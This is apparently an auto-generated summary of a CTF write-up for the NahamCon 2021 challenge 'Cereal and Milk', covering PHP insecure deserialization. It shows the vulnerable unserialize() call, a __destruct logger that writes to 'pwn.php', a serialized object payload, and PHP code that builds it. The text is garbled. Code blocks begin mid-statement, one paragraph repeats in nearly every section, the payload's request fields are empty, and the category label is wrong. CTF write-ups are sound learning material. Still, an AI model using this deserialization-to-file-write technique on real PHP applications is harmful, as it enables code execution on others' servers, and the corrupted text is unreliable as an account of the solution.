# Cereal and Milk

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7927C9CE736A14CB`
> Repository: xnomas/Nahamcon-2021-Writeups
> Original path: cereal_and_milk/README.md
> Source: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/cereal_and_milk/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

In index.php: So what do we actually have to do? Create a serialized object, input that and get code execution. Don't believe me? You'll see.

## Concept

In index.php: So what do we actually have to do? Create a serialized object, input that and get code execution. Don't believe me? You'll see.

## Objective

Reproduce the documented solution for Cereal and Milk and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Looking at the source code
- Looking at the source code (command 2)
- Payload
- Payload (command 2)

## Tools

file

## Phases

### exploitation: Looking at the source code

In index.php: So what do we actually have to do? Create a serialized object, input that and get code execution. Don't believe me? You'll see.

```php
Coming soon.";
       # echo print_r($output);
        
    }

    public function cereal_and_milk()
    {
     echo $this->cereal . " is the best cereal btw.";   
    }

}

$input = $_POST['serdata'];
$output = unserialize($input);

$app = new CerealAndMilk;
$app -> cereal_and_milk($output);

?>
```

### exploitation: Looking at the source code (command 2)

In index.php: So what do we actually have to do? Create a serialized object, input that and get code execution. Don't believe me? You'll see.

```php
logs , "a");
            fwrite($request_log, $this->request);
            fwrite($request_log, "\r\n");
            fclose($request_log);
        }
}

?>
```

### analysis: Payload

The payload may be generated using php code: log.php Great! That one directory looks strange, just change the system() command to cat ndwbr7pVKNCrhs-CerealnMilk/flag.txt and here we go!: The payload O:13:"CerealAndMilk":3:{s:3:"log";a:2:{i:0;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}i:1;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}}s:6:"cereal";a:2:{i:0;s:8:"Frosties";i:1;s:8:"Frosties";}s:4:"milk";a:2:{i:0;s:4:"full";i:1;s:4:"full";} Amazing! We have the flag

```php
logs = "pwn.php";
		$this->request = "";
		$this->cereal = "Frosties";
		$this->milk = "full";
	}

}

$cer = new CerealAndMilk();
echo serialize($cer);
echo "\n";
?>
```

### analysis: Payload (command 2)

The payload may be generated using php code: log.php Great! That one directory looks strange, just change the system() command to cat ndwbr7pVKNCrhs-CerealnMilk/flag.txt and here we go!: The payload O:13:"CerealAndMilk":3:{s:3:"log";a:2:{i:0;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}i:1;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}}s:6:"cereal";a:2:{i:0;s:8:"Frosties";i:1;s:8:"Frosties";}s:4:"milk";a:2:{i:0;s:4:"full";i:1;s:4:"full";} Amazing! We have the flag

```php
logs='pwn.php';
        $this->request='';
    }

    public function __destruct()
        {
            $request_log = fopen($this->logs , "a");
            fwrite($request_log, $this->request);
            fwrite($request_log, "\r\n");
            fclose($request_log);
        }
}

?>
```

### analysis: Payload (command 3)

The payload may be generated using php code: log.php Great! That one directory looks strange, just change the system() command to cat ndwbr7pVKNCrhs-CerealnMilk/flag.txt and here we go!: The payload O:13:"CerealAndMilk":3:{s:3:"log";a:2:{i:0;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}i:1;O:3:"log":2:{s:4:"logs";s:7:"pwn.php";s:7:"request";s:59:"";}}s:6:"cereal";a:2:{i:0;s:8:"Frosties";i:1;s:8:"Frosties";}s:4:"milk";a:2:{i:0;s:4:"full";i:1;s:4:"full";} Amazing! We have the flag

```php
log[0] = new log();
        $this->cereal[0] = 'Frosties';
        $this->milk[0] = 'full';
        $this->log[1] = new log();
        $this->cereal[1] = 'Frosties';
        $this->milk[1] = 'full';
    }

}

$cer = new CerealAndMilk();
echo serialize($cer);
echo "\n";

?>
```

## Source

- Repository: `xnomas/Nahamcon-2021-Writeups`
- Path: `cereal_and_milk/README.md`
- Commit: `b043e15b29b0613b1f5748449a934c4a180fcdf8`
- URL: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/cereal_and_milk/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
